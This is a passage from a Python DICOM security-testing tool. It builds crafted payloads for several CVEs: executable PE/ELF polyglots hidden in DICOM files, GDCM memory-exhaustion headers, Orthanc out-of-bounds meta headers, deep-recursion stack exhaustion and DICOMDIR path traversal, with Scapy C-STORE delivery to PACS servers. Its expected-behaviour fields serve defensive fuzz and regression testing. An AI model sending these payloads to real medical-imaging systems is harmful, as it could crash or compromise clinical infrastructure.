                          'container_format': 'magic+len32+body',
                          'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                          'sop_instance_uid': container_meta[
                              'carrier_sop_instance_uid'],
                          'carrier': 'secondary_capture_image',
                          **container_meta}
            ))

        # Tests 19-22: ELF coverage to match the PE side, for a Linux target.
        # Until now ELF had two payloads to PE's ten, so a Linux PACS or
        # scanner was being tested against a fraction of the surface.

        # 19: the ELF32 variant of test 12. Elf32_Phdr orders its fields
        # differently from Elf64_Phdr — p_flags is last rather than second —
        # so a reader that handles one layout and assumes the other reads
        # segment permissions out of the wrong offset.
        results.append(AttackResult(
            name='cve_2019_11687_19_elf32_private_element',
            category='cve',
            payload=CVEAttacks._elfdicom(bits=32),
            description='ELFDICOM with a 32-bit ELF whose program header '
                        'table and PT_LOAD live in a private OB element',
            expected_behavior='Scanner should follow e_phoff regardless of ELF '
                              'class; Elf32_Phdr is not Elf64_Phdr with '
                              'smaller fields',
            metadata={'cve': 'CVE-2019-11687', 'polyglot': 'ELF',
                      'zone': 'private_element', 'elf_bits': 32}
        ))

        # 20: ELF fragmentation, which reaches a region the PE version cannot.
        # See CVEAttacks._fragmented_elfdicom.
        elf_fragged, elf_frags = CVEAttacks._fragmented_elfdicom()
        results.append(AttackResult(
            name='cve_2019_11687_20_elf_fragmented_zones',
            category='cve',
            payload=elf_fragged,
            description='ELF split across the preamble tail, a private '
                        'element, an element padding tail and the trailing '
                        'region',
            expected_behavior='Scanner should follow the program header table '
                              'rather than match a contiguous image, and must '
                              'not assume PE alignment rules bound where an '
                              'ELF segment can sit',
            metadata={'cve': 'CVE-2019-11687', 'polyglot': 'ELF',
                      'zone': 'fragmented', 'elf_bits': 64,
                      'fragments': elf_frags}
        ))

        # 21 and 22: ELF on an object a PACS will actually keep — the Linux
        # counterpart of test 16. ET_DYN ships alongside ET_EXEC because
        # modern Linux toolchains emit DICOM binaries as shared objects, and
        # file(1) reports them differently; a scanner keyed on 'ELF
        # executable' misses every DICOM on the system.
        for suffix, name, elf_type in (
                ('21', 'elf_in_storable_image', ELF_TYPE_EXEC),
                ('22', 'elf_pie_in_storable_image', ELF_TYPE_DYN)):
            carried_elf, elf_meta = CVEAttacks._elfdicom_on_carrier(
                elf_type=elf_type)
            results.append(AttackResult(
                name=f'cve_2019_11687_{suffix}_{name}',
                category='cve',
                payload=carried_elf,
                description=f'ELFDICOM ({elf_meta["elf_type"]}) embedded in a '
                            'complete Secondary Capture object that still '
                            'renders its image',
                expected_behavior='PACS should reject or strip the executable; '
                                  'a rejection here is about the payload, not '
                                  'about an incomplete object',
                metadata={'cve': 'CVE-2019-11687', 'polyglot': 'ELF',
                          'zone': 'private_element',
                          'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                          'sop_instance_uid': elf_meta[
                              'carrier_sop_instance_uid'],
                          'carrier': 'secondary_capture_image',
                          **elf_meta}
            ))

        # Test 23: the construction exactly as the paper documents it, with
        # the carrier at (0009,0000) and no private creator. See
        # CVEAttacks._pedicom_published_tag for why the rest of the catalog
        # deviates and why this one does not.
        results.append(AttackResult(
            name='cve_2019_11687_23_published_group_length_tag',
            category='cve',
            payload=CVEAttacks._pedicom_published_tag(),
            description='PEDICOM whose PE image sits in (0009,0000) with no '
                        'private creator, matching the published reference '
                        'implementation',
            expected_behavior='Scanner should inspect private-group values '
                              'whatever element number they use, and a '
                              'validator should flag an OB value in a Group '
                              'Length tag',
            metadata={'cve': 'CVE-2019-11687', 'polyglot': 'PE',
                      'zone': 'private_element', 'pe_bits': 64,
                      'private_tag': '(0009,0000)',
                      'conformance': 'non-conformant-by-design',
                      'bug_class': 'group-length-tag-as-carrier'}
        ))

        # Where each payload keeps its foreign content.
        #
        # This is a property of the payload, not of any transport. Content
        # inside a Data Element travels on anything that moves DICOM objects.
        # Content in the 128-byte preamble, or past the final Data Element,
        # only travels on something that moves whole *files*: PS3.10 puts both
        # regions outside the Data Set, so DIMSE C-STORE leaves them behind
        # and the receiver writes its own preamble, while DICOMweb STOW-RS
        # posts instances as application/dicom and carries them intact.
        #
        # Measured against a pynetdicom Storage SCP rather than assumed: every
        # payload whose content lives in the preamble or the trailing region
        # arrives as an ordinary object with nothing in it, and the fragmented
        # ones do not decode as a Data Set at all. Which means, plainly: no
        # executable polyglot survives C-STORE as a loadable image, because
        # MZ, \x7fELF and the Mach-O magic all sit at offset 0 and e_lfanew at
        # 0x3C.
        #
        # transport.survives() combines this with what a transport carries, so
        # adding a transport does not mean re-tagging the catalog — which is
        # exactly what the old per-payload 'survives_cstore' flag would have
        # required.
        IN_DATA_SET = {'private_element', 'element_padding'}
        for result in results:
            result.metadata['payload_region'] = (
                REGION_DATA_SET if result.metadata.get('zone') in IN_DATA_SET
                else REGION_WHOLE_FILE)
            # Every payload here asks an archive the same question, and the
            # answer that matters is "yes" — the premise of CVE-2019-11687 is
            # that a PACS keeps a file which is also an executable. Whether
            # acceptance is *scorable* depends on whether the mechanism
            # reached the archive at all, which only the transport knows.
            result.metadata.setdefault('finding_on',
                                       ProtocolMonitor.FINDING_ON_STORE)

        return results

    # -------------------------------------------------------------------------
    # CVE-2026-3650: GDCM memory-leak / resource-exhaustion via non-standard VR
    # -------------------------------------------------------------------------

    @staticmethod
    def cve_2026_3650_gdcm_vr_memory_leak() -> List[AttackResult]:
        """
        CVE-2026-3650 (CISA ICSMA-26-083-01, CWE-401): Grassroots DICOM (GDCM)
        3.2.2 memory-leak denial of service when parsing malformed File Meta
        Information containing non-standard VR types.

        Root cause in GDCM (``gdcmFileMetaInformation.cxx``, ``gdcmVR.cxx``,
        ``gdcmByteValue.cxx``, ``gdcmReader.cxx``):

        1. ``VR::GetVRTypeFromFile`` coerces any 2-byte printable ASCII VR
           (``' '..'~'``) not in the 34 standard VRs to ``VR::UN``. Because
           ``VR::UN`` has the ``VR::VL32`` bit set, ``VR::Read`` consumes 2
           reserved bytes and ``ReadExplicitDataElement`` reads a 32-bit
           ``VL`` instead of a 16-bit length.
        2. Both ``ReadExplicitDataElement`` and ``ReadImplicitDataElement``
           allocate a raw pointer ``ByteValue *bv = new ByteValue;``, call
           ``bv->SetLength(vl)`` (which runs ``std::vector<char>::resize(l)``
           on the heap), and then check ``if (!bv->Read<TSwap>(is)) return
           false;`` *before* ``de.SetValue(*bv)`` binds ``bv`` to a
           ``gdcm::SmartPointer<Value>``. When ``is.read`` hits EOF on a short
           file/stream, the function returns ``false`` and permanently leaks
           both ``bv`` and its multi-hundred-MB / multi-GB heap vector.
        3. If ``(0002,0000)`` itself carries a non-standard VR, ``Read`` throws
           ``Exception("INVALID")`` and ``Reader::InternalReadCommon`` falls
           back to ``FileMetaInformation::ReadCompat`` -> ``ReadCompatInternal``.
           There ``VR::IsValid`` (which lacks the ``VR::UN`` fallback) returns
           ``false``, switches to ``TransferSyntax::Implicit``, rewinds 6 bytes,
           and calls ``ReadImplicitDataElement`` — reading the 2 VR bytes + 2
           length bytes as a 32-bit ``VL`` and leaking ``bv`` on EOF. The same
           ``ReadCompat`` path is entered at offset 0 when ``gdcm::Reader``
           parses a preamble-less stream (``haspreamble == false``) that starts
           with Group ``0002``.
        """
        results = []
        base_ds = minimal_dataset()
        common_meta = {
            'cve': 'CVE-2026-3650',
            'advisory': 'ICSMA-26-083-01',
            'cwe': 'CWE-401',
            'library': 'GDCM',
            'affected_versions': 'GDCM 3.2.2',
            'bug_class': 'allocation-exhaustion',
        }

        # Test 1: non-standard VR 'ZZ' on a meta element, 32-bit length ~4 GB.
        # 0xFFFFFFF0 > 0xFFFF forces Element.encode into the long-form layout
        # (VR + 2 reserved + 4-byte length), matching how GDCM maps 'ZZ' to
        # VR::UN (VL32) and reads a 32-bit length into ByteValue::SetLength.
        df = DicomFile()
        df.set_meta(
            sop_class_uid=SECONDARY_CAPTURE_SOP_CLASS_UID,
            sop_instance_uid='1.2.3.4.5.3650.1',
            transfer_syntax=EXPLICIT_VR_LE_UID,
        )
        df.file_meta.add_element(
            Element.raw(tag=0x00020099, vr=b'ZZ', value=b'', length=0xFFFFFFF0)
        )
        df.dataset = base_ds
        results.append(AttackResult(
            name='cve_2026_3650_01_nonstandard_vr_huge_length',
            category='cve',
            payload=df.encode(),
            description='Meta element with non-standard VR "ZZ" declaring a '
                        '~4 GB 32-bit length from a tiny Part-10 file',
            expected_behavior='Parser must bound/stream allocation by available '
                              'bytes and release ByteValue on short read',
            metadata=dict(
                common_meta,
                payload_region=REGION_WHOLE_FILE,
                target_func='gdcm::FileMetaInformation::Read / ReadExplicitDataElement',
                target_field='(0002,0099) non-standard VR',
            ),
        ))

        # Test 2: unknown VR 'QQ' on Private Information (0002,0102) with an
        # even ~2 GB 32-bit length (even so ByteValue::SetLength does not trip
        # !l.IsOdd() before Internal.resize).
        df = DicomFile()
        df.set_meta(
            sop_class_uid=SECONDARY_CAPTURE_SOP_CLASS_UID,
            sop_instance_uid='1.2.3.4.5.3650.2',
            transfer_syntax=EXPLICIT_VR_LE_UID,
        )
        df.file_meta.add_element(
            Element.raw(tag=0x00020102, vr=b'QQ', value=b'\x00\x00',
                        length=0x7FFFFFFE)
        )
        df.dataset = base_ds
        results.append(AttackResult(
            name='cve_2026_3650_02_unknown_vr_private_info',
            category='cve',
            payload=df.encode(),
            description='Private Information (0002,0102) with unknown VR "QQ" '
                        'and a ~2 GB declared length',
            expected_behavior='Parser must not pre-allocate the declared length '
                              'or leak ByteValue on EOF',
            metadata=dict(
                common_meta,
                payload_region=REGION_WHOLE_FILE,
                target_func='gdcm::FileMetaInformation::Read / ReadExplicitDataElement',
                target_field='(0002,0102) Private Information',
            ),
        ))

        # Test 3: UN (Unknown) VR in the meta header with a 32-bit oversized
        # length (companion probe exercising the same VL32 ReadExplicitDataElement
        # raw-ByteValue leak without VR coercion).
        df = DicomFile()
        df.set_meta(
            sop_class_uid=SECONDARY_CAPTURE_SOP_CLASS_UID,
            sop_instance_uid='1.2.3.4.5.3650.3',
            transfer_syntax=EXPLICIT_VR_LE_UID,
        )
        df.file_meta.add_element(
            Element.raw(tag=0x00020099, vr=b'UN', value=b'', length=0xFFFFFFF0)
        )
        df.dataset = base_ds
        results.append(AttackResult(
            name='cve_2026_3650_03_un_vr_oversized_length',
            category='cve',
            payload=df.encode(),
            description='UN-typed meta element declaring ~4 GB with no payload',
            expected_behavior='Parser must validate declared length against the '
                              'remaining file size and free ByteValue on failure',
            metadata=dict(
                common_meta,
                payload_region=REGION_WHOLE_FILE,
                target_func='gdcm::FileMetaInformation::Read / ReadExplicitDataElement',
                target_field='(0002,0099) UN oversized length',
            ),
        ))

        # Test 4: short-form non-standard VR 'ZZ' header desynchronization.
        # On disk, (0002,0099) is a self-contained 16-bit short-form element
        # ([02 00 99 00][5A 5A][08 00]['ZZZZ1234']). GDCM's GetVRTypeFromFile
        # maps 'ZZ' -> VR::UN (VL32), so VR::Read swallows the 2-byte length
        # (0x0008) as reserved bytes and ReadExplicitDataElement reads 'ZZZZ'
        # (0x5A5A5A5A = ~1.41 GiB) as the 32-bit VL, resizes ByteValue::Internal
        # to ~1.41 GiB, hits EOF in bv->Read(is), and returns false without
        # freeing bv.
        df_desync = DicomFile()
        df_desync.set_meta(
            sop_class_uid=SECONDARY_CAPTURE_SOP_CLASS_UID,
            sop_instance_uid='1.2.3.4.5.3650.4',
            transfer_syntax=EXPLICIT_VR_LE_UID,
        )
        df_desync.file_meta.add_element(
            Element.raw(tag=0x00020099, vr=b'ZZ', value=b'ZZZZ1234', length=8)
        )
        df_desync.dataset = base_ds
        part10_desync = df_desync.encode()
        results.append(AttackResult(
            name='cve_2026_3650_04_short_form_nonstandard_vr_vl32_desync',
            category='cve',
            payload=part10_desync,
            description='Short-form meta element (0002,0099) with VR "ZZ" and '
                        'value "ZZZZ1234" that GDCM promotes to VL32 (0x5A5A5A5A '
                        '~1.41 GiB) and leaks on EOF',
            expected_behavior='Parser must not promote an unknown VR to VL32 '
                              'without bounds-checking or leak ByteValue on EOF',
            metadata=dict(
                common_meta,
                payload_region=REGION_WHOLE_FILE,
                target_func='gdcm::VR::GetVRTypeFromFile + ReadExplicitDataElement',
                target_field='(0002,0099) short-form non-standard VR "ZZ"',
                leaked_allocation_bytes=0x5A5A5A5A,
            ),
        ))

        # Test 5: (0002,0000) Group Length encoded with non-standard VR 'ZZ'
        # triggering FileMetaInformation::ReadCompatInternal ->
        # ReadImplicitDataElement leak. FileMetaInformation::Read throws on
        # vr != VR::UL; ReadCompatInternal sees VR::IsValid("ZZ") == false,
        # switches to Implicit VR, seeks back 6 bytes, and reads 'ZZ\x5a\x5a'
        # (0x5A5A5A5A ~1.41 GiB) as the 32-bit implicit VL into a leaked
        # raw ByteValue.
        meta_tail = (
            Element(0x0002, 0x0001, 'OB', b'\x00\x01').encode()
            + Element(0x0002, 0x0002, 'UI', SECONDARY_CAPTURE_SOP_CLASS_UID).encode()
            + Element(0x0002, 0x0003, 'UI', '1.2.3.4.5.3650.5').encode()
            + Element(0x0002, 0x0010, 'UI', EXPLICIT_VR_LE_UID).encode()
        )
        grouplen_nonstd = (
            b'\x00' * PART10_PREAMBLE_LEN
            + DICM_PREFIX
            + struct.pack('<HH', 0x0002, 0x0000)
            + b'ZZ\x5a\x5a'
            + struct.pack('<I', len(meta_tail))
            + meta_tail
            + base_ds
        )
        results.append(AttackResult(
            name='cve_2026_3650_05_grouplen_nonstandard_vr_readcompat_implicit_leak',
            category='cve',
            payload=grouplen_nonstd,
            description='File Meta Group Length (0002,0000) with non-standard '
                        'VR "ZZ" steering GDCM ReadCompatInternal into '
                        'ReadImplicitDataElement with VL=0x5A5A5A5A (~1.41 GiB)',
            expected_behavior='ReadCompatInternal/ReadImplicitDataElement must '
                              'validate implicit VL and release ByteValue on EOF',
            metadata=dict(
                common_meta,
                payload_region=REGION_WHOLE_FILE,
                target_func='gdcm::FileMetaInformation::ReadCompatInternal / ReadImplicitDataElement',
                target_field='(0002,0000) File Meta Group Length VR "ZZ"',
                leaked_allocation_bytes=0x5A5A5A5A,
            ),
        ))

        # Test 6: Scapy DICOM DAST C-STORE P-DATA-TF sequence carrying the
        # unstripped Part-10 + non-standard VR Group 0002 payload in the Data
        # PDV. Standard DIMSE C-STORE strips Part-10 headers before sending;
        # framing the association + C_STORE_RQ P_DATA_TF + release as explicit
        # Scapy steps delivers the intact Group 0002 'ZZ' header over the wire
        # to SCPs that hand incoming Data PDV streams/buffers to gdcm::Reader.
        scapy_seq_payload, scapy_seq_steps = _cstore_sequence_bytes(
            dataset=part10_desync,
            sop_class_uid=SECONDARY_CAPTURE_SOP_CLASS_UID,
            sop_instance_uid='1.2.3.4.5.3650.6',
        )
        results.append(AttackResult(
            name='cve_2026_3650_06_scapy_cstore_pdata_file_meta_vr_leak',
            category='cve',
            payload=scapy_seq_payload,
            description='Scapy C-STORE-RQ P-DATA-TF DAST sequence delivering an '
                        'unstripped Part-10 Group 0002 non-standard VR "ZZ" '
                        'payload inside the Data PDV',
            expected_behavior='SCP/GDCM reader must reject or bound Group 0002 '
                              'non-standard VR lengths without leaking heap memory',
            metadata=dict(
                common_meta,
                target_role='scp-server',
                delivery='scapy-cstore-sequence',
                steps=scapy_seq_steps,
                sop_class_uid=SECONDARY_CAPTURE_SOP_CLASS_UID,
                sop_instance_uid='1.2.3.4.5.3650.6',
                target_func='gdcm::FileMetaInformation::Read / ReadExplicitDataElement',
                target_field='(0002,0099) non-standard VR "ZZ" in C-STORE Data PDV',
                leaked_allocation_bytes=0x5A5A5A5A,
            ),
        ))

        # Test 7: Scapy DICOM C-STORE preamble-less Data Set starting with
        # Group 0002 elements (no 128-byte preamble). Because is_part10() is
        # False, C-STORE and --cstore-file keep the leading Group 0002 elements
        # on the wire. When an SCP parses the received preamble-less stream with
        # gdcm::Reader (haspreamble == false -> FileMetaInformation::ReadCompat
        # -> ReadCompatInternal -> ReadExplicitDataElement), GDCM sees tag
        # (0002,0000) UL followed by (0002,0099) VR 'ZZ', coerces 'ZZ' to
        # VR::UN (VL32), and leaks the ~1.41 GiB ByteValue buffer on EOF.
        meta_in_dataset = (
            Element(0x0002, 0x0001, 'OB', b'\x00\x01').encode()
            + Element(0x0002, 0x0010, 'UI', EXPLICIT_VR_LE_UID).encode()
            + Element.raw(tag=0x00020099, vr=b'ZZ', value=b'ZZZZ1234',
                          length=8).encode()
        )
        preambleless_cstore = (
            Element(0x0002, 0x0000, 'UL', len(meta_in_dataset)).encode()
            + meta_in_dataset
            + base_ds
        )
        results.append(AttackResult(
            name='cve_2026_3650_07_scapy_cstore_readcompat_group0002_vr_leak',
            category='cve',
            payload=preambleless_cstore,
            description='Preamble-less C-STORE Data Set starting with Group 0002 '
                        'and non-standard VR "ZZ" to trigger gdcm::Reader '
                        'ReadCompat -> ReadExplicitDataElement memory leak over DIMSE',
            expected_behavior='SCP/GDCM reader must not parse unstripped Group '
                              '0002 non-standard VRs in a Data Set into a leaked '
                              '32-bit ByteValue allocation',
            metadata=dict(
                common_meta,
                target_role='scp-server',
                delivery_hint='cstore',
                transfer_syntax=EXPLICIT_VR_LE_UID,
                encoded_transfer_syntax=EXPLICIT_VR_LE_UID,
                sop_class_uid=SECONDARY_CAPTURE_SOP_CLASS_UID,
                sop_instance_uid='1.2.3.4.5.3650.7',
                target_func='gdcm::FileMetaInformation::ReadCompatInternal / ReadExplicitDataElement',
                target_field='(0002,0099) preamble-less Group 0002 VR "ZZ"',
                leaked_allocation_bytes=0x5A5A5A5A,
            ),
        ))

        return results

    # -------------------------------------------------------------------------
    # CVE-2026-5437 / CVE-2026-5442: Orthanc DicomStreamReader meta-header OOB
    # -------------------------------------------------------------------------

    @staticmethod
    def cve_2026_5437_meta_header_oob() -> List[AttackResult]:
        """
        CVE-2026-5437 (CERT/CC VU#536588): out-of-bounds read in Orthanc's
        ``DicomStreamReader::HandleMetaHeader`` while parsing the Part-10
        Group 0002 meta header (Orthanc <= 1.12.10; fixed in 1.12.11).

        In Orthanc <= 1.12.10, ``HandlePreamble`` reads the 144-byte preamble +
        ``(0002,0000)`` Group Length and calls ``reader_.Schedule(length)``.
        Once ``block`` of size ``length`` arrives, ``HandleMetaHeader`` loops
        over elements inside ``block`` and calls ``value.assign(p + pos + 8,
        length)`` (for ``IsShortExplicitTag(vr)``) or ``value.assign(p + pos +
        12, length)`` (for long-form VRs such as ``OB``/``UN``) *without*
        checking ``pos + 8 + length <= block.size()`` or ``pos + 12 + length <=
        block.size()``, reading past the end of the ``std::string`` heap buffer.
        """
        results = []
        base_ds = minimal_dataset()

        # Test 1: File Meta Group Length (0002,0000) over-declares the meta
        # group, so a reader that trusts (0002,0000) schedules/consumes "meta"
        # bytes past the Group 0002 elements into the Data Set and past EOF.
        df = DicomFile()
        df.set_meta(
            sop_class_uid=SECONDARY_CAPTURE_SOP_CLASS_UID,
            sop_instance_uid='1.2.3.4.5',
            transfer_syntax='1.2.840.10008.1.2.1',
        )
        df.file_meta._group_length_override = 0x7FFFFFFF
        df.dataset = base_ds
        results.append(AttackResult(
            name='cve_2026_5437_01_grouplen_overdeclared',
            category='cve',
            payload=df.encode(),
            description='File Meta Group Length declares 2 GB of meta; actual '
                        'header is a few dozen bytes',
            expected_behavior='Reader must clamp meta parsing to the buffer size',
            metadata={'cve': 'CVE-2026-5437', 'related_cve': 'CVE-2026-5442',
                      'cve_batch': 'CVE-2026-5437..5445', 'product': 'Orthanc',
                      'payload_region': REGION_WHOLE_FILE,
                      'bug_class': 'oob-read',
                      'target_func': 'Orthanc::DicomStreamReader::HandleMetaHeader',
                      'target_field': '(0002,0000) File Meta Group Length'}
        ))

        # Test 2: short-form meta element (IsShortExplicitTag(UI) == true) whose
        # 16-bit declared length (0xFFF0) exceeds the scheduled meta block size,
        # triggering value.assign(p + pos + 8, 0xFFF0) out-of-bounds read in
        # DicomStreamReader::HandleMetaHeader.
        meta_body = Element(0x0002, 0x0010, 'UI', EXPLICIT_VR_LE_UID).encode()
        meta_body += struct.pack('<HH', 0x0002, 0x0012) + b'UI'
        meta_body += struct.pack('<H', 0xFFF0)  # declared 65520 inside small block
        meta_body += b'1.2.3.4'
        payload = b'\x00' * 128 + b'DICM'
        payload += struct.pack('<HH', 0x0002, 0x0000) + b'UL' + struct.pack('<H', 4)
        payload += struct.pack('<I', len(meta_body))
        payload += meta_body + base_ds
        results.append(AttackResult(
            name='cve_2026_5437_02_element_length_past_eof',
            category='cve',
            payload=payload,
            description='Short-form meta element (0002,0012) UI declares 0xFFF0 '
                        'bytes inside a 43-byte scheduled meta block '
                        '(value.assign OOB read)',
            expected_behavior='Reader must check pos + 8 + length <= block.size()',
            metadata={'cve': 'CVE-2026-5437', 'related_cve': 'CVE-2026-5442',
                      'product': 'Orthanc',
                      'payload_region': REGION_WHOLE_FILE,
                      'bug_class': 'oob-read',
                      'target_func': 'Orthanc::DicomStreamReader::HandleMetaHeader',
                      'target_field': '(0002,0012) Implementation Class UID'}
        ))

        # Test 3: long-form meta element (!IsShortExplicitTag(OB)) in the
        # else-if (pos + 12 <= block.size()) branch of HandleMetaHeader with a
        # 32-bit length (0xFFFFFFF4) that wraps 32-bit pos + 12 + length and
        # exceeds block.size() in value.assign(p + pos + 12, length).
        meta_body = Element(0x0002, 0x0010, 'UI', EXPLICIT_VR_LE_UID).encode()
        meta_body += struct.pack('<HH', 0x0002, 0x0102) + b'OB'
        meta_body += b'\x00\x00'                    # reserved == 0 (required by HandleMetaHeader)
        meta_body += struct.pack('<I', 0xFFFFFFF4)  # 32-bit length in long-form branch
        meta_body += b'\x00\x00\x00\x00'
        payload = b'\x00' * 128 + b'DICM'
        payload += struct.pack('<HH', 0x0002, 0x0000) + b'UL' + struct.pack('<H', 4)
        payload += struct.pack('<I', len(meta_body))
        payload += meta_body + base_ds
        results.append(AttackResult(
            name='cve_2026_5437_03_length_arithmetic_overflow',
            category='cve',
            payload=payload,
            description='Long-form meta element (0002,0102) OB with 32-bit '
                        'length 0xFFFFFFF4 in HandleMetaHeader long-VR branch',
            expected_behavior='Reader must use size_t overflow-safe bounds checks '
                              'in the 32-bit meta-header branch',
            metadata={'cve': 'CVE-2026-5437', 'related_cve': 'CVE-2026-5442',
                      'product': 'Orthanc',
                      'payload_region': REGION_WHOLE_FILE,
                      'bug_class': 'oob-read',
                      'target_func': 'Orthanc::DicomStreamReader::HandleMetaHeader',
                      'target_field': '(0002,0102) Private Information OB'}
        ))

        # Test 4: Group Length under-declares, then a real element follows; the
        # reader mis-tracks where meta ends and reads Group 0002 bytes as Data Set.
        df = DicomFile()
        df.set_meta(
            sop_class_uid=SECONDARY_CAPTURE_SOP_CLASS_UID,
            sop_instance_uid='1.2.3.4.5',
            transfer_syntax='1.2.840.10008.1.2.1',
        )
        df.file_meta._group_length_override = 2
        df.dataset = base_ds
        results.append(AttackResult(
            name='cve_2026_5437_04_grouplen_underdeclared',
            category='cve',
            payload=df.encode(),
            description='File Meta Group Length declares only 2 bytes of a '
                        'multi-element meta header',
            expected_behavior='Reader must reconcile group length with parsed '
                              'element extents',
            metadata={'cve': 'CVE-2026-5437', 'related_cve': 'CVE-2026-5442',
                      'product': 'Orthanc',
                      'payload_region': REGION_WHOLE_FILE,
                      'bug_class': 'oob-read',
                      'target_func': 'Orthanc::DicomStreamReader::HandleMetaHeader',
                      'target_field': '(0002,0000) File Meta Group Length'}
        ))

        # Test 5: Scapy C-STORE P-DATA-TF sequence delivering the unstripped
        # Part-10 short-form (0002,0012) 0xFFF0 OOB meta header in the Data PDV
        # so standard C-STORE Part-10 stripping does not discard Group 0002.
        scapy_oob_payload, scapy_oob_steps = _cstore_sequence_bytes(
            dataset=results[1].payload,
            sop_class_uid=SECONDARY_CAPTURE_SOP_CLASS_UID,
            sop_instance_uid='1.2.3.4.5.5437.5',
        )
        results.append(AttackResult(
            name='cve_2026_5437_05_scapy_cstore_pdata_meta_header_oob',
            category='cve',
            payload=scapy_oob_payload,
            description='Scapy C-STORE-RQ P-DATA-TF sequence delivering the '
                        'unstripped Part-10 Group 0002 (0002,0012) 0xFFF0 OOB '
                        'header inside the Data PDV',
            expected_behavior='SCP stream reader must bound Group 0002 element '
                              'lengths inside a C-STORE Data PDV',
            metadata={'cve': 'CVE-2026-5437', 'related_cve': 'CVE-2026-5442',
                      'product': 'Orthanc',
                      'target_role': 'scp-server',
                      'delivery': 'scapy-cstore-sequence',
                      'steps': scapy_oob_steps,
                      'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                      'sop_instance_uid': '1.2.3.4.5.5437.5',
                      'payload_region': REGION_WHOLE_FILE,
                      'bug_class': 'oob-read',
                      'target_func': 'Orthanc::DicomStreamReader::HandleMetaHeader',
                      'target_field': '(0002,0012) Implementation Class UID'}
        ))

        return results

    # -------------------------------------------------------------------------
    # CVE-2026-10528: Orthanc/DCMTK stack overflow in DcmItem::read
    # -------------------------------------------------------------------------

    @staticmethod
    def cve_2026_10528_dcmitem_read_stack() -> List[AttackResult]:
        """
        CVE-2026-10528: stack-based buffer overflow reached through
        ``DcmItem::read`` (OrthancFramework FromDcmtkBridge / DCMTK parser).

        Like the use-after-free entries (32135/24793/24794), these are
        *structural triggers / regression seeds*: a single static buffer cannot
        by itself guarantee a stack smash, so the payloads steer the recursive
        ``DcmItem::read`` descent — deeply nested items/sequences — into the
        vulnerable path rather than reproducing the overflow deterministically.
        Best used as a grey-box seed against the already-instrumented DCMTK
        parse target; the engine mutates around the structure.
        """
        results = []

        # Test 1: deeply nested undefined-length sequences — each level recurses
        # one frame deeper into DcmItem::read.
        depth = 2000
        data = b''
        for _ in range(depth):
            data += struct.pack('<HH', 0x0008, 0x1115)  # Referenced Series Sequence
            data += b'SQ' + b'\x00\x00'
            data += struct.pack('<I', 0xFFFFFFFF)       # undefined length
            data += struct.pack('<HH', 0xFFFE, 0xE000)  # item start
            data += struct.pack('<I', 0xFFFFFFFF)       # undefined-length item
        results.append(AttackResult(
            name='cve_2026_10528_01_deep_sequence_recursion',
            category='cve',
            payload=data,
            description=f'{depth} nested undefined-length sequences driving '
                        'DcmItem::read recursion',
            expected_behavior='Parser must bound nesting depth to avoid stack '
                              'exhaustion',
            metadata={'cve': 'CVE-2026-10528', 'product': 'Orthanc/DCMTK',
                      'delivery_hint': 'cstore',
                      'transfer_syntax': '1.2.840.10008.1.2.1',
                      'structural_trigger': True,
                      'bug_class': 'recursion-stack-exhaustion',
                      'target_func': 'DcmItem::read'}
        ))

        # Test 2: deeply nested defined-length items — the explicit-length
        # variant of the same recursive descent.
        depth = 1500
        # Build inside-out so each item's declared length covers its children.
        inner = b''
        for _ in range(depth):
            seq_hdr = struct.pack('<HH', 0x0008, 0x1115) + b'SQ' + b'\x00\x00'
            item_hdr = struct.pack('<HH', 0xFFFE, 0xE000)
            item_body = item_hdr + struct.pack('<I', len(inner)) + inner
            inner = seq_hdr + struct.pack('<I', len(item_body)) + item_body
        results.append(AttackResult(
            name='cve_2026_10528_02_deep_defined_length_items',
            category='cve',
            payload=inner,
            description=f'{depth} nested defined-length items reaching '
                        'DcmItem::read',
            expected_behavior='Parser must bound recursion regardless of '
                              'defined vs undefined length',
            metadata={'cve': 'CVE-2026-10528', 'product': 'Orthanc/DCMTK',
                      'delivery_hint': 'cstore',
                      'transfer_syntax': '1.2.840.10008.1.2.1',
                      'structural_trigger': True,
                      'bug_class': 'recursion-stack-exhaustion',
                      'target_func': 'DcmItem::read'}
        ))

        # Test 3: nested sequences wrapped in a Part 10 file so the trigger is
        # reached via the normal DcmItem::read entry, not a raw fragment.
        depth = 1000
        inner = b''
        for _ in range(depth):
            inner += struct.pack('<HH', 0x0040, 0xA730)  # Content Sequence
            inner += b'SQ' + b'\x00\x00'
            inner += struct.pack('<I', 0xFFFFFFFF)
            inner += struct.pack('<HH', 0xFFFE, 0xE000)
            inner += struct.pack('<I', 0xFFFFFFFF)
        for _ in range(depth):
            inner += struct.pack('<HH', 0xFFFE, 0xE00D) + struct.pack('<I', 0)
            inner += struct.pack('<HH', 0xFFFE, 0xE0DD) + struct.pack('<I', 0)
        df = DicomFile()
        df.set_meta(
            sop_class_uid=SECONDARY_CAPTURE_SOP_CLASS_UID,
            sop_instance_uid='1.2.3.4.5',
            transfer_syntax='1.2.840.10008.1.2.1',
        )
        df.dataset = inner
        results.append(AttackResult(
            name='cve_2026_10528_03_part10_nested_sequences',
            category='cve',
            payload=df.encode(),
            description=f'Part 10 file with {depth} balanced nested sequences',
            expected_behavior='Parser must bound nesting depth before the stack '
                              'is exhausted',
            metadata={'cve': 'CVE-2026-10528', 'product': 'Orthanc/DCMTK',
                      'delivery_hint': 'cstore',
                      'structural_trigger': True,
                      'bug_class': 'recursion-stack-exhaustion',
                      'target_func': 'DcmItem::read'}
        ))

        return results

    # -------------------------------------------------------------------------
    # CVE-2026-32711: pydicom FileSet/DICOMDIR ReferencedFileID path traversal
    # -------------------------------------------------------------------------

    @staticmethod
    def cve_2026_32711_dicomdir_traversal() -> List[AttackResult]:
        """
        CVE-2026-32711: path traversal in pydicom FileSet/DICOMDIR.

        A crafted DICOMDIR sets a directory record's Referenced File ID
        (0004,1500) to components that escape the File-set root. pydicom
        resolves the path only to confirm it exists, never checking it stays
        under the root, so FileSet ``copy()`` / ``write()`` /
        ``remove()+write(use_existing=True)`` perform file I/O outside the root
        — arbitrary read/copy and, in some flows, move/delete. Affects
        2.0.0-rc.1 .. 3.0.1; fixed in 2.4.5 / 3.0.2.

        Each payload is a complete Part 10 DICOMDIR (Media Storage Directory
        Storage, 1.2.840.10008.1.3.10) whose single IMAGE record carries a
        traversing Referenced File ID. ReferencedFileID is multi-valued CS:
        each path component is one backslash-delimited value.
        """
        results = []

        # Test 1: relative '..' escape (cross-platform; components join with the
